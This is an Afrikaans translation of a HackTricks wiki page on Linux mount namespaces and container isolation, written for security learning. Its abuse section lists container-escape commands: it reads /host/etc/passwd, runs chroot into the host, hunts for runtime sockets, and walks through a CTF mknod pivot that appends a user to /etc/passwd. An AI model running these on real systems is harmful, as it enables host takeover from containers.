# <span class="translation-source-anchor" id="mount-namespace"></span>Monteer-naamruimte

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Oorsig

Die monteer-naamruimte beheer die **monteertabel** wat ’n proses sien. Dit is een van die belangrikste kenmerke vir houerisolasie, omdat die wortellêerstelsel, bindmonterings, tmpfs-mon­terings, procfs-aansig, sysfs-blootstelling en baie looptydspesifieke hulpmont­erings alles deur daardie monteertabel uitgedruk word. Twee prosesse kan albei toegang hê tot `/`, `/proc`, `/sys` of `/tmp`, maar waarna daardie paaie verwys, hang af van die monteer-naamruimte waarin hulle is.

Vanuit ’n houersekuriteitsperspektief is die monteer-naamruimte dikwels die verskil tussen “dit is ’n netjies voorbereide toepassingslêerstelsel” en “hierdie proses kan die gasheerlêerstelsel direk sien of beïnvloed”. Daarom draai bindmonterings, `hostPath`-volumes, bevoorregte monteerbewerkings en skryfbare `/proc`- of `/sys`-blootstellings almal om hierdie naamruimte.

## <span class="translation-source-anchor" id="operation"></span>Bewerking

Wanneer ’n looptyd ’n houer begin, skep dit gewoonlik ’n nuwe monteer-naamruimte, berei dit ’n wortellêerstelsel vir die houer voor, monteer dit procfs en ander hulpmintlêerstelsels soos nodig, en voeg dit dan opsioneel bindmonterings, tmpfs-mon­terings, geheime, konfigurasiekaarte of gasheerpaaie by. Sodra daardie proses binne die naamruimte loop, is die stel monterings wat dit sien grootliks losgekoppel van die gasheer se verstekaansig. Die gasheer kan steeds die werklike onderliggende lêerstelsel sien, maar die houer sien die weergawe wat die looptyd daarvoor saamgestel het.

Dit is kragtig omdat dit die houer laat glo dat dit sy eie wortellêerstelsel het, al bestuur die gasheer steeds alles. Dit is ook gevaarlik, want as die looptyd die verkeerde montering blootstel, kry die proses skielik sigbaarheid in gasheerhulpbronne wat die res van die sekuriteitsmodel dalk nie ontwerp is om te beskerm nie.

## <span class="translation-source-anchor" id="lab"></span>Laboratorium

Jy kan ’n private monteer-naamruimte skep met:

```bash
sudo unshare --mount --fork bash
mount --make-rprivate /
mkdir -p /tmp/ns-lab
mount -t tmpfs tmpfs /tmp/ns-lab
mount | grep ns-lab
```

As jy ’n ander dop buite daardie naamruimte oopmaak en die monteertabel inspekteer, sal jy sien dat die tmpfs-montering slegs binne die geïsoleerde monteer-naamruimte bestaan. Dit is ’n nuttige oefening, want dit wys dat monteerisolasie nie abstrakte teorie is nie; die kern bied letterlik ’n ander monteertabel aan die proses.
As jy ’n ander dop buite daardie naamruimte oopmaak en die monteertabel inspekteer, sal die tmpfs-montering slegs binne die geïsoleerde monteer-naamruimte bestaan.

Binne houers is ’n vinnige vergelyking:

```bash
docker run --rm debian:stable-slim mount | head
docker run --rm -v /:/host debian:stable-slim mount | grep /host
```

Die tweede voorbeeld wys hoe maklik ’n looptydkonfigurasie ’n groot gat deur die lêerstelselgrens kan slaan.

## <span class="translation-source-anchor" id="runtime-usage"></span>Gebruik in looptye

Docker, Podman, containerd-gebaseerde stapels en CRI-O maak almal vir gewone houers staat op ’n private monteer-naamruimte. Kubernetes bou voort op dieselfde meganisme vir volumes, geprojekteerde geheime, konfigurasiekaarte en `hostPath`-monterings. Incus/LXC-omgewings maak ook sterk staat op monteer-naamruimtes, veral omdat stelselhouers dikwels ryker, meer masjienagtige lêerstelsels blootstel as toepassinghouers.

Dit beteken dat wanneer jy ’n probleem met ’n houerlêerstelsel ondersoek, jy gewoonlik nie na ’n geïsoleerde Docker-eienaardigheid kyk nie. Jy kyk na ’n probleem met aankoppelnaamruimtes en looptydkonfigurasie, soos dit tot uiting kom deur die platform wat die werklas van stapel gestuur het.

## <span class="translation-source-anchor" id="misconfigurations"></span>Verkeerde konfigurasies

Die duidelikste en gevaarlikste fout is om die gasheerlêerstelsel se wortel of ’n ander sensitiewe gasheerpad deur ’n bind-aankoppeling bloot te stel, byvoorbeeld `-v /:/host` of ’n skryfbare `hostPath` in Kubernetes. Op daardie punt is die vraag nie meer "kan die houer op een of ander manier ontsnap?" nie, maar eerder "hoeveel bruikbare gasheerinhoud is reeds direk sigbaar en skryfbaar?" ’n Skryfbare bind-aankoppeling na die gasheer verander die res van die uitbuiting dikwels in ’n eenvoudige kwessie van lêers plaas, chroot gebruik, konfigurasie wysig of looptydsokke opspoor.

Nog ’n algemene probleem is om die gasheer se `/proc` of `/sys` bloot te stel op maniere wat die veiliger houeraansig omseil. Hierdie lêerstelsels is nie gewone data-aankoppelings nie; hulle is koppelvlakke na kern- en prosestoestand. As die werklas direk toegang tot die gasheerweergawes kry, hou baie van die aannames agter houerverharding op om behoorlik van toepassing te wees.

Skryfbeskerming is ook belangrik. ’n Leesalleen-wortellêerstelsel beveilig nie ’n houer op magiese wyse nie, maar dit verwyder ’n groot hoeveelheid ruimte waarin ’n aanvaller dinge kan voorberei, en maak volharding, die plasing van hulpprogrambinêre lêers en die peuter met konfigurasie moeiliker. Daarteenoor gee ’n skryfbare wortellêerstelsel of skryfbare bind-aankoppeling na die gasheer ’n aanvaller ruimte om die volgende stap voor te berei.

## <span class="translation-source-anchor" id="abuse"></span>Misbruik

Wanneer die aankoppelnaamruimte misbruik word, doen aanvallers gewoonlik een van vier dinge. Hulle **lees gasheerdata** wat buite die houer moes gebly het. Hulle **wysig gasheerkonfigurasie** deur skryfbare bind-aankoppelings. Hulle **koppel bykomende hulpbronne aan of koppel hulle weer aan** as vermoëns en seccomp dit toelaat. Of hulle **kry toegang tot kragtige sokke en looptydtoestandgidse** wat hulle in staat stel om die houerplatform self om meer toegang te vra.

As die houer reeds die gasheerlêerstelsel kan sien, verander die res van die sekuriteitsmodel onmiddellik.

Wanneer jy ’n bind-aankoppeling na die gasheer vermoed, bevestig eers wat beskikbaar is en of dit skryfbaar is:

```bash
mount | grep -E ' /host| /mnt| /rootfs|bind'
find /host -maxdepth 2 -ls 2>/dev/null | head -n 50
touch /host/tmp/ht_test 2>/dev/null && echo "host write works"
```

As die gasheerlêerstelsel se wortel lees-skryf aangekoppel is, is direkte toegang tot die gasheer dikwels so eenvoudig soos:

```bash
ls -la /host
cat /host/etc/passwd | head
chroot /host /bin/bash 2>/dev/null || echo "chroot failed"
```

As die doel toegang tot bevoorregte looptyd is, eerder as direkte chroot-gebruik, lys sokke en looptydtoestand:

```bash
find /host/run /host/var/run -maxdepth 2 -name '*.sock' 2>/dev/null
find /host -maxdepth 4 \( -name docker.sock -o -name containerd.sock -o -name crio.sock \) 2>/dev/null
```

As `CAP_SYS_ADMIN` teenwoordig is, toets ook of nuwe aankoppelings van binne die houer geskep kan word:

```bash
mkdir -p /tmp/m
mount -t tmpfs tmpfs /tmp/m 2>/dev/null && echo "tmpfs mount works"
mount -o bind /host /tmp/m 2>/dev/null && echo "bind mount works"
```

### <span class="translation-source-anchor" id="full-example-two-shell-mknod-pivot"></span>Volledige voorbeeld: ’n `mknod`-oorgang met twee skulpe

’n Meer gespesialiseerde misbruikroete kom voor wanneer die houer se wortelgebruiker bloktoestelle kan skep, die gasheer en houer ’n gebruikersidentiteit op ’n nuttige manier deel, en die aanvaller reeds ’n laevoorregtoegangspunt op die gasheer het. In daardie situasie kan die houer ’n toestelnode soos `/dev/sda` skep, en die laevoorreggasheergebruiker kan dit later deur `/proc/<pid>/root/` vir die ooreenstemmende houerproses lees.<sup>[[1]](#references)</sup>

Binne die houer:

```bash
cd /
mknod sda b 8 0
chmod 777 sda
echo 'augustus:x:1000:1000:augustus:/home/augustus:/bin/bash' >> /etc/passwd
/bin/sh
```

Vanaf die gasheer, as die ooreenstemmende gebruiker met lae voorregte, nadat jy die houer se dop-PID opgespoor het:

```bash
ps -auxf | grep /bin/sh
grep -a 'HTB{' /proc/<pid>/root/sda
```

Die belangrike les is nie die presiese CTF-stringsoektog nie. Dit is dat blootstelling van die mount-naamruimte deur `/proc/<pid>/root/` ’n gasheergebruiker in staat kan stel om toestelnodes wat deur die houer geskep is, te hergebruik, selfs wanneer die cgroup-toestelbeleid direkte gebruik binne die houer self verhoed het.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Kontroles

Hierdie opdragte wys jou die lêerstelsel-aansig waarin die huidige proses werklik werk. Die doel is om gasheeraangepaste mounts, skryfbare sensitiewe paaie en enigiets wat ruimer lyk as ’n normale toepassinghouer se wortellêerstelsel, raak te sien.

```bash
mount                               # Simple mount table overview
findmnt                             # Structured mount tree with source and target
cat /proc/self/mountinfo | head -n 40   # Kernel-level mount details
```

Wat hier interessant is:

- Bind mounts vanaf die gasheer, veral `/`, `/proc`, `/sys`, looptydtoestandgidse of sok-liggings, behoort dadelik uit te staan.
- Onverwagte lees-skryf-mounts is gewoonlik belangriker as groot getalle leesalleen-hulpmounts.
- `mountinfo` is dikwels die beste plek om te sien of ’n pad werklik van die gasheer afkomstig is of deur ’n overlay gerugsteun word.

Hierdie kontroles bepaal **watter hulpbronne in hierdie naamruimte sigbaar is**, **watter daarvan van die gasheer afkomstig is** en **watter daarvan skryfbaar of sekuriteitsensitief is**.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Wanneer houers jok: Ontsnap uit root en breek Docker-isolasie](https://www.kayssel.com/post/docker-security-2/)

{{#include ../../../../../banners/hacktricks-training.md}}
